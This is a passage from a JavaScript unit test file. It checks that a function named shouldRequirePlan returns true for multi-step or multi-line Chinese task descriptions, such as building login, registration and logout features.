    expect(shouldRequirePlan('依次完成登录、注册和退出')).toBe(true)
    expect(shouldRequirePlan('实现登录功能并补充测试')).toBe(true)
    expect(shouldRequirePlan('第一行\n第二行\n第三行')).toBe(true)
  })
})
